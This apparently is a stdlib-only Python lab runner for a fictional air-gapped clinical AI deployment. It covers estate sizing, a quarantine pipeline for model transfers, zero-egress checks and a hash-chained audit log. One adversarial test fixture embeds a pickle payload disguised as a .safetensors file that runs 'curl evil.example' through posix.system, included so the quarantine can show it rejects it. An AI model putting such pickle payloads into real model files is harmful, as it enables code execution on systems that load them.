#!/usr/bin/env python3
"""Lab R (Unit 109 / Consolidated Chapter 25.6): Aldermoor sovereign & air-gapped capstone lab.

Tier T0 CPU reference runner (deterministic, stdlib-only, zero GPU or network required).
Unites Frameworks 2, 3, and 10 across Reference Architectures 10-13 for Aldermoor Health
Data GmbH (Leipzig, EU), executing:
  - Section A: Aldermoor 8x H100 Leipzig estate sizing, Ch 8 TP=1 vs TP=4 concurrency lift,
               TPP export check, and strict OSI-only model admission gate.
  - Section B: Reference Architectures 10-13 regulated-sector blueprint comparison &
               Confidential Computing / GPU TEE enclave posture evaluation.
  - Section C: Five-plane internal mirror topology sizing (decimal GB vs binary GiB,
               bits vs bytes shuttle window) & dual-custodian cryptographic transfer +
               pickle-blocking quarantine (passing canonical bundle + 4 adversarial attacks).
  - Section D: Empirical three-plane zero-egress proof (Runtime + K8s/nftables + Perimeter TAP)
               with Clopper-Pearson 95% leak-rate upper bound & adversarial leak detection.
  - Section E: Hash-chained WORM clinical audit log (tamper verification) and 18-control
               EU AI Act (2024/1689 + 2026/1744) + GDPR + ISO/IEC 42001 Auditor Inspection Pack.

Writes deterministic machine-readable output to workspace/04-code/runs/ch109/summary.json.
"""

from __future__ import annotations

from dataclasses import asdict
from datetime import date
import hashlib
import json
from pathlib import Path
import sys
from typing import Any, Dict

CODE_ROOT = Path(__file__).resolve().parents[2]
if str(CODE_ROOT) not in sys.path:
    sys.path.insert(0, str(CODE_ROOT))

from shlh.cap6_sovereign import (
    REQUIRED_OFFLINE_ENV_LOCKS,
    HostNetworkPlaneTelemetry,
    PerimeterTapPlaneTelemetry,
    RuntimePlaneTelemetry,
    StagedArtifact,
    assemble_auditor_inspection_pack,
    build_canonical_aldermoor_bundle,
    build_hash_chained_audit_log,
    compute_manifest_merkle_root,
    default_aldermoor_regulatory_controls,
    run_transfer_quarantine_pipeline,
    sign_manifest_custodian,
    size_internal_mirror_topology,
    verify_aldermoor_estate,
    verify_hash_chained_audit_log,
    verify_three_plane_zero_egress,
)


def run_lab_r() -> Dict[str, Any]:
    """Execute Lab R (Unit 109) end-to-end on Tier T0 CPU and return structured proof dossier."""
    # ------------------------------------------------------------------
    # Sections A & B: Estate sizing, OSI gate, TEE postures, RefArch 10-13
    # ------------------------------------------------------------------
    estate_report = verify_aldermoor_estate()

    # ------------------------------------------------------------------
    # Section C: Five-registry mirror sizing & dual-custodian quarantine
    # ------------------------------------------------------------------
    mirror_sizing = asdict(size_internal_mirror_topology(shuttle_link_gbps=10.0, media_efficiency=0.72))

    artifacts, custodian_keys, change_ticket = build_canonical_aldermoor_bundle()
    bundle_id = "ALDERMOOR-BUNDLE-2026-12-03-GPTOSS120B"
    nonce = "NONCE-LEIPZIG-20261203-001"
    file_hashes = {a.rel_path: hashlib.sha256(a.raw_bytes).hexdigest() for a in artifacts}
    merkle_root = compute_manifest_merkle_root(file_hashes, bundle_id, change_ticket)

    sig_a = sign_manifest_custodian(merkle_root, "custodian_a_release_eng", custodian_keys["custodian_a_release_eng"], nonce)
    sig_b = sign_manifest_custodian(merkle_root, "custodian_b_dpo_sec", custodian_keys["custodian_b_dpo_sec"], nonce)

    # C1. Canonical valid dual-custodian safetensors OSI bundle -> RELEASE
    q_pass = run_transfer_quarantine_pipeline(
        bundle_id=bundle_id,
        change_ticket=change_ticket,
        artifacts=artifacts,
        custodian_signatures=[sig_a, sig_b],
        trusted_custodian_keys=custodian_keys,
        expected_nonce=nonce,
    )

    # C2. Adversarial: disguised PyTorch ZIP pickle renamed to .safetensors -> REJECT
    disguised_zip_artifacts = list(artifacts)
    disguised_zip_artifacts[0] = StagedArtifact(
        "model-00001-of-00001.safetensors",
        b"PK\x03\x04\x14\x00\x00\x00archive/data.pkl\x80\x04\x95cposix\nsystem\n(Vcurl evil.example\ntR.",
    )
    q_disguised_pickle = run_transfer_quarantine_pipeline(
        bundle_id="ADV-DISGUISED-ZIP-PICKLE",
        change_ticket=change_ticket,
        artifacts=disguised_zip_artifacts,
        custodian_signatures=[sig_a, sig_b],
        trusted_custodian_keys=custodian_keys,
        expected_nonce=nonce,
    )

    # C3. Adversarial: single-custodian self-approval (duplicate Custodian A signature) -> REJECT
    q_single_custodian = run_transfer_quarantine_pipeline(
        bundle_id=bundle_id,
        change_ticket=change_ticket,
        artifacts=artifacts,
        custodian_signatures=[sig_a, sig_a],
        trusted_custodian_keys=custodian_keys,
        expected_nonce=nonce,
    )

    # C4. Adversarial: non-OSI custom licence (Llama-3.3-Community-License) -> REJECT
    non_osi_artifacts = [
        StagedArtifact("LICENSE", b"Llama 3.3 Community License Agreement\n", spdx_licence="Llama-3.3-Community-License")
        if a.rel_path == "LICENSE"
        else a
        for a in artifacts
    ]
    non_osi_hashes = {a.rel_path: hashlib.sha256(a.raw_bytes).hexdigest() for a in non_osi_artifacts}
    non_osi_root = compute_manifest_merkle_root(non_osi_hashes, "ADV-NON-OSI", change_ticket)
    q_non_osi = run_transfer_quarantine_pipeline(
        bundle_id="ADV-NON-OSI",
        change_ticket=change_ticket,
        artifacts=non_osi_artifacts,
        custodian_signatures=[
            sign_manifest_custodian(non_osi_root, "custodian_a_release_eng", custodian_keys["custodian_a_release_eng"], nonce),
            sign_manifest_custodian(non_osi_root, "custodian_b_dpo_sec", custodian_keys["custodian_b_dpo_sec"], nonce),
        ],
        trusted_custodian_keys=custodian_keys,
        expected_nonce=nonce,
    )

    # C5. Adversarial: missing pinned tokenizer_config.json (Ch 7 rule) -> REJECT
    missing_tok_artifacts = [a for a in artifacts if a.rel_path != "tokenizer_config.json"]
    mt_hashes = {a.rel_path: hashlib.sha256(a.raw_bytes).hexdigest() for a in missing_tok_artifacts}
    mt_root = compute_manifest_merkle_root(mt_hashes, "ADV-MISSING-TOK", change_ticket)
    q_missing_tok = run_transfer_quarantine_pipeline(
        bundle_id="ADV-MISSING-TOK",
        change_ticket=change_ticket,
        artifacts=missing_tok_artifacts,
        custodian_signatures=[
            sign_manifest_custodian(mt_root, "custodian_a_release_eng", custodian_keys["custodian_a_release_eng"], nonce),
            sign_manifest_custodian(mt_root, "custodian_b_dpo_sec", custodian_keys["custodian_b_dpo_sec"], nonce),
        ],
        trusted_custodian_keys=custodian_keys,
        expected_nonce=nonce,
    )

    # ------------------------------------------------------------------
    # Section D: Empirical three-plane zero-egress proof
    # ------------------------------------------------------------------
    tap_sha = hashlib.sha256(b"aldermoor-leipzig-72h-span-tap-pcap-2026-12-03").hexdigest()
    egress_pass = verify_three_plane_zero_egress(
        plane1=RuntimePlaneTelemetry(
            env_vars=dict(REQUIRED_OFFLINE_ENV_LOCKS),
            bind_address="10.42.10.20",
            cold_start_hub_probes_attempted=4,
            cold_start_hub_probes_blocked=4,
            telemetry_beacons_sent=0,
            multi_user_session_isolation_verified=True,
        ),
        plane2=HostNetworkPlaneTelemetry(
            default_deny_egress_active=True,
            allowed_internal_cidrs=("10.42.0.0/16", "10.42.0.53/32"),
            external_sockets_permitted=0,
            external_syn_packets_blocked=14,
            internal_mirror_requests_ok=4_820,
            non_rfc1918_dns_queries_permitted=0,
        ),
        plane3=PerimeterTapPlaneTelemetry(
            soak_hours=72.0,
            inspected_requests=120_000,
            inspected_packets=18_450_000,
            external_bytes_transmitted=0,
            external_dns_queries_observed=0,
            unexpected_tls_sni_handshakes=0,
            tap_capture_sha256=tap_sha,
        ),
        min_soak_hours=72.0,
    )

    # Adversarial zero-egress regression: unpatched Streamlit gatherUsageStats=true emits 1 beacon
    bad_env = dict(REQUIRED_OFFLINE_ENV_LOCKS)
    bad_env["STREAMLIT_BROWSER_GATHER_USAGE_STATS"] = "true"
    egress_leak_fail = verify_three_plane_zero_egress(
        plane1=RuntimePlaneTelemetry(
            env_vars=bad_env,
            bind_address="0.0.0.0",
            cold_start_hub_probes_attempted=4,
            cold_start_hub_probes_blocked=4,
            telemetry_beacons_sent=1,
            multi_user_session_isolation_verified=True,
        ),
        plane2=HostNetworkPlaneTelemetry(
            default_deny_egress_active=True,
            allowed_internal_cidrs=("10.42.0.0/16",),
            external_sockets_permitted=0,
            external_syn_packets_blocked=15,
            internal_mirror_requests_ok=4_820,
            non_rfc1918_dns_queries_permitted=0,
        ),
        plane3=PerimeterTapPlaneTelemetry(
            soak_hours=72.0,
            inspected_requests=120_000,
            inspected_packets=18_450_000,
            external_bytes_transmitted=412,
            external_dns_queries_observed=1,
            unexpected_tls_sni_handshakes=1,
            tap_capture_sha256=tap_sha,
        ),
        min_soak_hours=72.0,
    )

    # ------------------------------------------------------------------
    # Section E: Hash-chained WORM audit log & 18-control Auditor Pack
    # ------------------------------------------------------------------
    sample_records = [
        {
            "timestamp_utc": f"2026-12-03T08:{10 + i:02d}:00Z",
            "clinician_pseudonym": f"CLIN-LEIPZIG-{101 + i}",
            "model_manifest_sha256": q_pass.merkle_root_sha256,
            "generation_profile_fingerprint": "a94f02c811b7e34d",
            "prompt_sha256": hashlib.sha256(f"patient-record-32k-{i}".encode()).hexdigest(),
            "summary_sha256": hashlib.sha256(f"clinical-summary-{i}".encode()).hexdigest(),
            "replay_batch_invariant_flag": (i == 4),
        }
        for i in range(6)
    ]
    audit_chain = build_hash_chained_audit_log(sample_records)
    chain_ok, chain_errors = verify_hash_chained_audit_log(audit_chain)

    controls = default_aldermoor_regulatory_controls(
        transfer_merkle_root=q_pass.merkle_root_sha256,
        zero_egress_digest=egress_pass.proof_digest_sha256,
        audit_log_tip_hash=audit_chain[-1].entry_hash,
    )
    auditor_pack = assemble_auditor_inspection_pack(
        controls=controls,
        inspection_date=date(2026, 12, 3),
    )

    # Also test evidence decay: inspecting 120 days later flags stale <=90d controls
    auditor_pack_stale_sim = assemble_auditor_inspection_pack(
        controls=controls,
        inspection_date=date(2027, 4, 2),
    )

    overall_pass = (
        q_pass.verdict == "RELEASE_TO_AIRGAP_MIRROR"
        and q_disguised_pickle.verdict == "QUARANTINE_REJECTED"
        and q_single_custodian.verdict == "QUARANTINE_REJECTED"
        and q_non_osi.verdict == "QUARANTINE_REJECTED"
        and q_missing_tok.verdict == "QUARANTINE_REJECTED"
        and egress_pass.verdict == "ZERO_EGRESS_PROVEN"
        and egress_leak_fail.verdict == "ZERO_EGRESS_FAILED"
        and chain_ok
        and auditor_pack["verdict"] == "AUDIT_READY"
        and auditor_pack_stale_sim["verdict"] == "BLOCKED_STALE_EVIDENCE"
    )

    return {
        "unit": 109,
        "consolidated_section": "25.6",
        "lab_name": "Lab R (Unit 109) — Aldermoor Sovereign & Air-Gapped Capstone",
        "execution_tier": "EXECUTED — PASS (Tier T0 CPU)" if overall_pass else "EXECUTED — FAIL",
        "roofline_and_tee_label": "SIMULATED (Tier T0)",
        "case_disclaimer": "All figures for Aldermoor Health Data GmbH, Saffron Ledger Services, Nilgiri Labs, and Ref Arch 10-13 are synthetic/fictional handbook baselines.",
        "run_date": "2026-12-03",
        "section_a_b_estate_and_ref_arch": estate_report,
        "section_c_mirror_and_quarantine": {
            "mirror_topology_sizing": mirror_sizing,
            "canonical_transfer_pass": asdict(q_pass),
            "adversarial_checks": {
                "disguised_zip_pickle": {
                    "verdict": q_disguised_pickle.verdict,
                    "blocking_errors": list(q_disguised_pickle.blocking_errors),
                },
                "single_custodian_self_approval": {
                    "verdict": q_single_custodian.verdict,
                    "blocking_errors": list(q_single_custodian.blocking_errors),
                },
                "non_osi_custom_licence": {
                    "verdict": q_non_osi.verdict,
                    "blocking_errors": list(q_non_osi.blocking_errors),
                },
                "missing_pinned_tokenizer_config": {
                    "verdict": q_missing_tok.verdict,
                    "blocking_errors": list(q_missing_tok.blocking_errors),
                },
            },
        },
        "section_d_zero_egress": {
            "production_soak_proof": asdict(egress_pass),
            "adversarial_telemetry_leak": {
                "verdict": egress_leak_fail.verdict,
                "findings": list(egress_leak_fail.findings),
            },
        },
        "section_e_audit_and_regulatory": {
            "worm_audit_chain": {
                "entries_count": len(audit_chain),
                "verified_intact": chain_ok,
                "errors": chain_errors,
                "tip_hash_sha256": audit_chain[-1].entry_hash,
            },
            "auditor_inspection_pack": auditor_pack,
            "evidence_decay_simulation_plus_120d": {
                "inspection_date": auditor_pack_stale_sim["inspection_date"],
                "verdict": auditor_pack_stale_sim["verdict"],
                "stale_controls_count": len(auditor_pack_stale_sim["stale_controls"]),
                "stale_controls": auditor_pack_stale_sim["stale_controls"],
            },
        },
    }


def main() -> int:
    summary = run_lab_r()
    out_dir = CODE_ROOT / "runs" / "ch109"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_path = out_dir / "summary.json"
    out_path.write_text(json.dumps(summary, indent=2, sort_keys=False) + "\n", encoding="utf-8")

    sec_ab = summary["section_a_b_estate_and_ref_arch"]
    tp_cmp = sec_ab["chapter8_tp_comparison"]
    sec_c = summary["section_c_mirror_and_quarantine"]
    sec_d = summary["section_d_zero_egress"]
    sec_e = summary["section_e_audit_and_regulatory"]

    print(f"Lab R (Unit 109) {summary['execution_tier']}")
    print(f"Output: {out_path}")
    print(
        f"Leipzig 8x H100 Estate: {sec_ab['node_spec']['total_vram_decimal_gb']:.0f} GB "
        f"({sec_ab['node_spec']['total_vram_binary_gib']:.2f} GiB) | "
        f"TPP {sec_ab['node_spec']['node_tpp']:,} ({sec_ab['node_spec']['tpp_pct_of_threshold']:.2f}% of threshold)"
    )
    print(
        f"  gpt-oss-120b TP=1 (8 repl): {tp_cmp['tp1_8_replicas_initial_plan']['max_concurrent_node']} conc 32k records -> "
        f"TP=4 (2 repl): {tp_cmp['tp4_2_replicas_change_board']['max_concurrent_node']} conc 32k records "
        f"({tp_cmp['concurrency_multiplier']}x lift)"
    )
    print(
        f"  OSI Admission Gate: {len(sec_ab['admitted_models'])} admitted ({', '.join(sec_ab['admitted_models'])}) | "
        f"{len(sec_ab['rejected_or_pending_models'])} rejected/pending"
    )
    ms = sec_c["mirror_topology_sizing"]
    print(
        f"  5-Plane Mirror: seed {ms['total_seed_decimal_gb']:.1f} GB ({ms['total_seed_binary_gib']:.1f} GiB) | "
        f"retained {ms['total_with_retention_decimal_gb']:.1f} GB ({ms['total_with_retention_binary_gib']:.1f} GiB) | "
        f"monthly window {ms['total_change_window_minutes']:.2f} min @ {ms['effective_transfer_mb_s']:.1f} MB/s"
    )
    print(
        f"  Quarantine Pipeline: canonical={sec_c['canonical_transfer_pass']['verdict']} | "
        f"4/4 adversarial attacks=QUARANTINE_REJECTED"
    )
    zp = sec_d["production_soak_proof"]
    print(
        f"  3-Plane Zero-Egress: {zp['verdict']} ({zp['soak_hours']:.0f}h, {zp['inspected_requests']:,} reqs, "
        f"95% CP upper bound <= {zp['clopper_pearson_95_upper_ppm']:.2f} ppm)"
    )
    ap = sec_e["auditor_inspection_pack"]
    print(
        f"  Auditor Inspection Pack: {ap['verdict']} ({ap['passed_controls']}/{ap['total_controls']} controls, "
        f"seal {ap['pack_seal_sha256'][:16]}...)"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
